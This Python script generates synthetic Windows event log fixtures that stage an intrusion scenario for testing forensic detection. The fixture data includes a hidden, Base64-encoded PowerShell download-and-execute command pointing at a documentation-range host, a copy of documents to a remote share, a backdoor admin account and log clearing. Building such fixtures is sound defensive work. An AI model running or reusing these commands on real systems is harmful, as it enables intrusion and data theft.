#!/usr/bin/env python3
"""Generates synthetic Windows event logs (.evtx) for the descriptions under
windows/Microsoft.Windows.EventLog (ADR 0039). Usage: make_evtx_fixtures.py <catalog-dir>

Own writer following the public format description (file header, 64 KiB chunks, binary
XML with template instances and substitution values, names inline on first occurrence, checksums).
All values are made up: computer LANTERN-PC, user quorvin, addresses from the
documentation ranges 192.0.2.0/24 and 203.0.113.0/24, recognisably synthetic SIDs.
"""
import base64
import struct, sys, zlib, uuid
from datetime import datetime, timezone
from pathlib import Path

CHUNK = 65536
SID_USER = "S-1-5-21-1000000001-1000000002-1000000003-1001"
SID_ADMIN = "S-1-5-21-1000000001-1000000002-1000000003-500"
COMPUTER = "LANTERN-PC.harbour.example"


def ft(iso):
    dt = datetime.fromisoformat(iso).replace(tzinfo=timezone.utc)
    return int(dt.timestamp() * 10_000_000) + 116444736000000000


def sid_bytes(s):
    p = s.split("-")
    rev, auth, subs = int(p[1]), int(p[2]), [int(x) for x in p[3:]]
    return bytes([rev, len(subs)]) + auth.to_bytes(6, "big") + b"".join(struct.pack("<I", x) for x in subs)


def u16s(s):
    return s.encode("utf-16-le")


# value types
T_STR, T_U16, T_U32, T_U64, T_HEX64, T_FT, T_SID, T_GUID, T_BINXML = 0x01, 0x06, 0x08, 0x0A, 0x15, 0x11, 0x13, 0x0F, 0x21


def encode(ty, v):
    if ty == 0x04:
        return bytes([v])
    if ty == T_STR:
        return u16s(v)
    if ty == T_U16:
        return struct.pack("<H", v)
    if ty == T_U32:
        return struct.pack("<I", v)
    if ty in (T_U64, T_HEX64, T_FT):
        return struct.pack("<Q", v)
    if ty == T_SID:
        return sid_bytes(v)
    if ty == T_GUID:
        return uuid.UUID(v).bytes_le
    raise ValueError(ty)


class Chunk:
    """Builds a chunk; offsets in binary XML are relative to the chunk start."""

    def __init__(self):
        self.buf = bytearray(512)
        self.names = {}
        self.templates = {}

    # --- Binary XML ---------------------------------------------------------------
    def name(self, out, base, n):
        """Name reference; on first occurrence the name follows inline."""
        if n in self.names:
            out += struct.pack("<I", self.names[n])
            return
        off = base + len(out) + 4
        self.names[n] = off
        h = 0
        for ch in n:
            h = (h * 65599 + ord(ch)) & 0xFFFF
        out += struct.pack("<I", off) + struct.pack("<IHH", 0, h, len(n)) + u16s(n) + b"\0\0"

    def element(self, out, base, el):
        """el = (name, [(attr, value)], [children]) ; value/child: str (text) or ('sub', i, type, conditional)."""
        name, attrs, kids = el
        start = len(out)
        out += bytes([0x41 if attrs else 0x01]) + struct.pack("<H", 0xFFFF) + b"\0\0\0\0"
        self.name(out, base, name)
        if attrs:
            alen_pos = len(out)
            out += b"\0\0\0\0"
            a0 = len(out)
            for i, (an, av) in enumerate(attrs):
                out += bytes([0x46 if i + 1 < len(attrs) else 0x06])
                self.name(out, base, an)
                self.value(out, av)
            struct.pack_into("<I", out, alen_pos, len(out) - a0)
        if kids:
            out += b"\x02"
            for k in kids:
                if isinstance(k, tuple) and k[0] != "sub":
                    self.element(out, base, k)
                else:
                    self.value(out, k)
            out += b"\x04"
        else:
            out += b"\x03"
        struct.pack_into("<I", out, start + 3, len(out) - start - 7)

    def value(self, out, v):
        if isinstance(v, tuple):
            _, i, ty, cond = v
            out += bytes([0x0E if cond else 0x0D]) + struct.pack("<HB", i, ty)
        else:
            out += b"\x05\x01" + struct.pack("<H", len(v)) + u16s(v)

    def template(self, out, base, key, tree):
        """Template instance; definition inline on first use in the chunk."""
        out += b"\x0c\x01" + struct.pack("<I", zlib.crc32(key.encode()))
        if key in self.templates:
            out += struct.pack("<I", self.templates[key])
            return
        off = base + len(out) + 4
        self.templates[key] = off
        out += struct.pack("<I", off)
        out += struct.pack("<I", 0) + uuid.uuid5(uuid.NAMESPACE_URL, key).bytes_le
        size_pos = len(out)
        out += b"\0\0\0\0"
        frag = bytearray(b"\x0f\x01\x01\x00")
        self.element(frag, base + len(out), tree)
        frag += b"\x00"
        out += frag
        struct.pack_into("<I", out, size_pos, len(frag))

    def record(self, rid, written, key, tree, subs):
        base = len(self.buf) + 24
        body = bytearray(b"\x0f\x01\x01\x00")
        # The template's names must not come from the discarded trial run.
        saved = (dict(self.names), dict(self.templates))
        self.template(body, base, key, tree)
        vals = [encode(ty, v) if v is not None else b"" for ty, v in subs]
        body += struct.pack("<I", len(subs))
        for (ty, v), b in zip(subs, vals):
            body += struct.pack("<HBB", len(b), ty if v is not None else 0, 0)
        for b in vals:
            body += b
        body += b"\x00"
        size = 24 + len(body) + 4
        rec = struct.pack("<IIQQ", 0x2A2A, size, rid, written) + body + struct.pack("<I", size)
        if len(self.buf) + len(rec) > CHUNK:
            self.names, self.templates = saved
            return False
        self.buf += rec
        return True


SYSTEM_SUBS = 15  # 0..14 system, from 15 data


def event_tree(data_names, user_data=None):
    s = lambda i, ty, cond=False: ("sub", i, ty, cond)
    system = ("System", [], [
        ("Provider", [("Name", s(0, T_STR)), ("Guid", s(1, T_GUID, True))], []),
        ("EventID", [], [s(2, T_U16)]),
        ("Version", [], [s(3, 0x04)]),
        ("Level", [], [s(4, 0x04)]),
        ("Task", [], [s(5, T_U16)]),
        ("Opcode", [], [s(6, 0x04)]),
        ("Keywords", [], [s(7, T_HEX64)]),
        ("TimeCreated", [("SystemTime", s(8, T_FT))], []),
        ("EventRecordID", [], [s(9, T_U64)]),
        ("Execution", [("ProcessID", s(10, T_U32)), ("ThreadID", s(11, T_U32))], []),
        ("Channel", [], [s(12, T_STR)]),
        ("Computer", [], [s(13, T_STR)]),
        ("Security", [("UserID", s(14, T_SID, True))], []),
    ])
    if user_data:
        root, ns, names = user_data
        body = ("UserData", [], [(root, [("xmlns", ns)], [(n, [], [s(SYSTEM_SUBS + i, T_STR)]) for i, n in enumerate(names)])])
    else:
        body = ("EventData", [], [("Data", [("Name", n)], [s(SYSTEM_SUBS + i, T_STR)]) for i, n in enumerate(data_names)])
    return ("Event", [("xmlns", "http://schemas.microsoft.com/win/2004/08/events/event")], [system, body])


# types of the system values: Version/Level/Opcode as UInt8 (0x04)
def system_subs(provider, guid, eid, level, task, keywords, when, rid, channel, sid):
    return [(T_STR, provider), (T_GUID, guid), (T_U16, eid), (0x04, 0), (0x04, level), (T_U16, task),
            (0x04, 0), (T_HEX64, keywords), (T_FT, ft(when)), (T_U64, rid), (T_U32, 708), (T_U32, 1312),
            (T_STR, channel), (T_STR, COMPUTER), (T_SID, sid)]


def write_log(path, channel, provider, guid, events):
    """events: [(event_id, level, task, keywords, time, sid, data | None, user_data | None[, (provider, guid)])]"""
    chunks = [Chunk()]
    rid = 1
    default = (provider, guid)
    for ev in events:
        eid, level, task, kw, when, sid, data, user = ev[:8]
        provider, guid = ev[8] if len(ev) > 8 else default
        if user:
            root, ns, pairs = user
            tree = event_tree(None, (root, ns, [k for k, _ in pairs]))
            key = f"{provider}/{eid}/user"
            dsubs = [(T_STR, v) for _, v in pairs]
        else:
            tree = event_tree([k for k, _ in data])
            key = f"{provider}/{eid}/" + ",".join(k for k, _ in data)
            dsubs = [(T_STR, v) for _, v in data]
        subs = system_subs(provider, guid, eid, level, task, kw, when, rid, channel, sid) + dsubs
        if not chunks[-1].record(rid, ft(when), key, tree, subs):
            chunks.append(Chunk())
            assert chunks[-1].record(rid, ft(when), key, tree, subs)
        chunks[-1].last = rid
        chunks[-1].first = getattr(chunks[-1], "first", rid)
        rid += 1
    out = bytearray(4096)
    out[:8] = b"ElfFile\0"
    struct.pack_into("<QQQIHHH", out, 8, 0, len(chunks) - 1, rid, 128, 1, 3, 4096)
    struct.pack_into("<H", out, 42, len(chunks))
    struct.pack_into("<I", out, 120, 0)
    struct.pack_into("<I", out, 124, zlib.crc32(bytes(out[:120])))
    for c in chunks:
        b = c.buf
        free = len(b)
        b += bytes(CHUNK - len(b))
        b[:8] = b"ElfChnk\0"
        struct.pack_into("<QQQQ", b, 8, c.first, c.last, c.first, c.last)
        struct.pack_into("<III", b, 40, 128, 512, free)
        struct.pack_into("<I", b, 52, zlib.crc32(bytes(b[512:free])))
        struct.pack_into("<I", b, 124, zlib.crc32(bytes(b[:120]) + bytes(b[128:512])))
        out += b
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(bytes(out))


KG = ("Microsoft-Windows-Kernel-General", "a68ca8b7-004f-d7b6-a698-07e2de0f1f5d")
EVLOG = ("EventLog", "00000000-0000-0000-0000-000000000000")
USER32 = ("User32", "00000000-0000-0000-0000-000000000000")


def main():
    root = Path(sys.argv[1]) / "fixtures/Microsoft.Windows.EventLog/seed/Windows/System32/winevt/Logs"
    sec_guid = "54849625-5478-4994-a5ba-3e3b0328c30d"
    logon = lambda user, dom, sid, typ, ip, ws, lid: [
        ("SubjectUserSid", "S-1-5-18"), ("SubjectUserName", "LANTERN-PC$"), ("SubjectDomainName", "HARBOUR"),
        ("SubjectLogonId", "0x3e7"), ("TargetUserSid", sid), ("TargetUserName", user), ("TargetDomainName", dom),
        ("TargetLogonId", lid), ("LogonType", typ), ("LogonProcessName", "User32"),
        ("AuthenticationPackageName", "Negotiate"), ("WorkstationName", ws), ("IpAddress", ip), ("IpPort", "0"),
        ("ProcessName", "C:\\Windows\\System32\\svchost.exe")]
    write_log(root / "Security.evtx", "Security", "Microsoft-Windows-Security-Auditing", sec_guid, [
        (4625, 0, 12544, 0x8010000000000000, "2026-10-19T07:58:41", None,
         [("TargetUserName", "quorvin"), ("TargetDomainName", "HARBOUR"), ("Status", "0xc000006d"),
          ("SubStatus", "0xc000006a"), ("LogonType", "10"), ("WorkstationName", "KITE"), ("IpAddress", "203.0.113.50")], None),
        (4624, 0, 12544, 0x8020000000000000, "2026-10-19T08:02:13", None,
         logon("quorvin", "HARBOUR", SID_USER, "10", "203.0.113.50", "KITE", "0x5a3f1"), None),
        (4688, 0, 13312, 0x8020000000000000, "2026-10-19T08:04:55", None,
         [("SubjectUserSid", SID_USER), ("SubjectUserName", "quorvin"), ("SubjectDomainName", "HARBOUR"),
          ("SubjectLogonId", "0x5a3f1"), ("NewProcessId", "0x1a2c"), ("NewProcessName", "C:\\Windows\\System32\\cmd.exe"),
          ("TokenElevationType", "%%1937"), ("ProcessId", "0x10f0"),
          ("CommandLine", "cmd.exe /c copy C:\\Users\\quorvin\\Documents\\tides.xlsx \\\\192.0.2.77\\drop\\"),
          ("ParentProcessName", "C:\\Windows\\explorer.exe")], None),
        (4720, 0, 13824, 0x8020000000000000, "2026-10-19T08:06:30", None,
         [("TargetUserName", "kiteflyer"), ("TargetDomainName", "LANTERN-PC"),
          ("TargetSid", "S-1-5-21-1000000001-1000000002-1000000003-1002"), ("SubjectUserName", "quorvin"),
          ("SubjectDomainName", "HARBOUR")], None),
        (4732, 0, 13826, 0x8020000000000000, "2026-10-19T08:06:31", None,
         [("MemberName", "-"), ("MemberSid", "S-1-5-21-1000000001-1000000002-1000000003-1002"),
          ("TargetUserName", "Administrators"), ("TargetDomainName", "Builtin"), ("SubjectUserName", "quorvin")], None),
        (4634, 0, 12545, 0x8020000000000000, "2026-10-19T08:20:02", None,
         [("TargetUserSid", SID_USER), ("TargetUserName", "quorvin"), ("TargetDomainName", "HARBOUR"),
          ("TargetLogonId", "0x5a3f1"), ("LogonType", "10")], None),
        (1102, 4, 104, 0x4020000000000000, "2026-10-19T08:21:40", None, None,
         ("LogFileCleared", "http://manifests.microsoft.com/win/2004/08/windows/eventlog",
          [("SubjectUserSid", SID_USER), ("SubjectUserName", "quorvin"), ("SubjectDomainName", "HARBOUR"), ("SubjectLogonId", "0x5a3f1")])),
        # System time set back (4616).
        (4616, 0, 12288, 0x8020000000000000, "2026-10-19T08:22:10", None,
         [("SubjectUserSid", SID_USER), ("SubjectUserName", "quorvin"), ("SubjectDomainName", "HARBOUR"),
          ("SubjectLogonId", "0x5a3f1"), ("PreviousTime", "2026-10-19T08:22:10.0000000Z"),
          ("NewTime", "2026-10-12T09:00:00.0000000Z"), ("ProcessId", "0x1c20"),
          ("ProcessName", "C:\\Windows\\System32\\dllhost.exe")], None),
        # Encoded PowerShell command (-enc, Base64 over UTF-16LE), for encoded_powershell.
        (4688, 0, 13312, 0x8020000000000000, "2026-10-19T08:21:50", None,
         [("SubjectUserSid", SID_USER), ("SubjectUserName", "quorvin"), ("SubjectDomainName", "HARBOUR"),
          ("SubjectLogonId", "0x5a3f1"), ("NewProcessId", "0x1b40"),
          ("NewProcessName", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
          ("TokenElevationType", "%%1937"), ("ProcessId", "0x1a2c"),
          ("CommandLine", "powershell.exe -nop -w hidden -enc "
           + base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')".encode("utf-16-le")).decode()),
          ("ParentProcessName", "C:\\Windows\\System32\\cmd.exe")], None),
    ])
    write_log(root / "System.evtx", "System", "Service Control Manager", "555908d1-a6d7-4695-8e1e-26931d2012f4", [
        (7045, 4, 0, 0x8080000000000000, "2026-10-19T08:05:12", SID_USER,
         [("ServiceName", "lanternsvc"), ("ImagePath", "C:\\Windows\\System32\\lanternsvc.exe"),
          ("ServiceType", "user mode service"), ("StartType", "auto start"), ("AccountName", "LocalSystem")], None),
        # Startup, shutdown, time change (other providers in the System log).
        (12, 4, 0, 0x8000000000000000, "2026-10-19T07:50:02", "S-1-5-18",
         [("MajorVersion", "10"), ("MinorVersion", "0"), ("BuildVersion", "19045"),
          ("StartTime", "2026-10-19T07:50:01.5000000Z")], None, KG),
        (6005, 4, 0, 0x0080000000000000, "2026-10-19T07:50:20", None, [], None, EVLOG),
        (1, 4, 5, 0x8000000000000010, "2026-10-19T08:22:10", SID_USER,
         [("NewTime", "2026-10-12T09:00:00.0000000Z"), ("OldTime", "2026-10-19T08:22:10.0000000Z"), ("Reason", "2")], None, KG),
        (1074, 4, 0, 0x8080000000000000, "2026-10-12T09:05:00", SID_USER,
         [("param1", "C:\\Windows\\System32\\shutdown.exe (LANTERN-PC)"), ("param2", "LANTERN-PC"),
          ("param3", "Other (Unplanned)"), ("param4", "0x0"), ("param5", "restart"), ("param6", ""),
          ("param7", "HARBOUR\\quorvin")], None, USER32),
        (6006, 4, 0, 0x0080000000000000, "2026-10-12T09:05:10", None, [], None, EVLOG),
        (13, 4, 0, 0x8000000000000000, "2026-10-12T09:05:12", "S-1-5-18",
         [("StopTime", "2026-10-12T09:05:12.2500000Z")], None, KG),
        (6008, 2, 0, 0x0080000000000000, "2026-10-19T09:40:00", None,
         [("Data1", "08:39:58"), ("Data2", "19.10.2026")], None, EVLOG),
    ])
    write_log(root / "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx",
              "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
              "Microsoft-Windows-TerminalServices-LocalSessionManager", "5d896912-022d-40aa-a3a8-4fa5515c76d7", [
        (21, 4, 0, 0x1000000000000000, "2026-10-19T08:02:15", "S-1-5-18", None,
         ("EventXML", "Event_NS", [("User", "HARBOUR\\quorvin"), ("SessionID", "3"), ("Address", "203.0.113.50")])),
        (24, 4, 0, 0x1000000000000000, "2026-10-19T08:20:02", "S-1-5-18", None,
         ("EventXML", "Event_NS", [("User", "HARBOUR\\quorvin"), ("SessionID", "3"), ("Address", "203.0.113.50")])),
    ])
    write_log(root / "Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx",
              "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
              "Microsoft-Windows-TerminalServices-RemoteConnectionManager", "c76baa63-ae81-421c-b425-340b4b24157f", [
        (1149, 4, 0, 0x1000000000000000, "2026-10-19T08:02:12", "S-1-5-20", None,
         ("EventXML", "Event_NS", [("Param1", "quorvin"), ("Param2", "HARBOUR"), ("Param3", "203.0.113.50")])),
    ])
    write_log(root / "Microsoft-Windows-Windows Defender%4Operational.evtx",
              "Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender",
              "11cd958a-c507-4ef3-b3f2-5fd9dfbd2c78", [
        (5001, 4, 0, 0x8000000000000000, "2026-10-19T08:03:40", "S-1-5-18",
         [("Product Name", "Microsoft Defender Antivirus"), ("Product Version", "4.18.2010.7")], None),
        (1116, 3, 0, 0x8000000000000000, "2026-10-19T08:05:01", "S-1-5-18",
         [("Threat Name", "Trojan:Win32/Synthetic.A"), ("Path", "file:_C:\\Windows\\System32\\lanternsvc.exe"),
          ("Detection User", "HARBOUR\\quorvin"), ("Action Name", "Not Applicable")], None),
    ])
    write_log(root / "Microsoft-Windows-PowerShell%4Operational.evtx", "Microsoft-Windows-PowerShell/Operational",
              "Microsoft-Windows-PowerShell", "a0c1853b-5c40-4b15-8766-3cf1c58f985a", [
        (4104, 5, 2, 0x0, "2026-10-19T08:04:20", SID_USER,
         [("MessageNumber", "1"), ("MessageTotal", "1"),
          ("ScriptBlockText", "Get-ChildItem C:\\Users\\quorvin\\Documents -Filter *.xlsx | Compress-Archive -DestinationPath C:\\Users\\Public\\tides.zip"),
          ("ScriptBlockId", "8f9e2a17-6c3b-4e8d-9a51-2b7c0d4e6f10"), ("Path", "")], None),
    ])


if __name__ == "__main__":
    main()
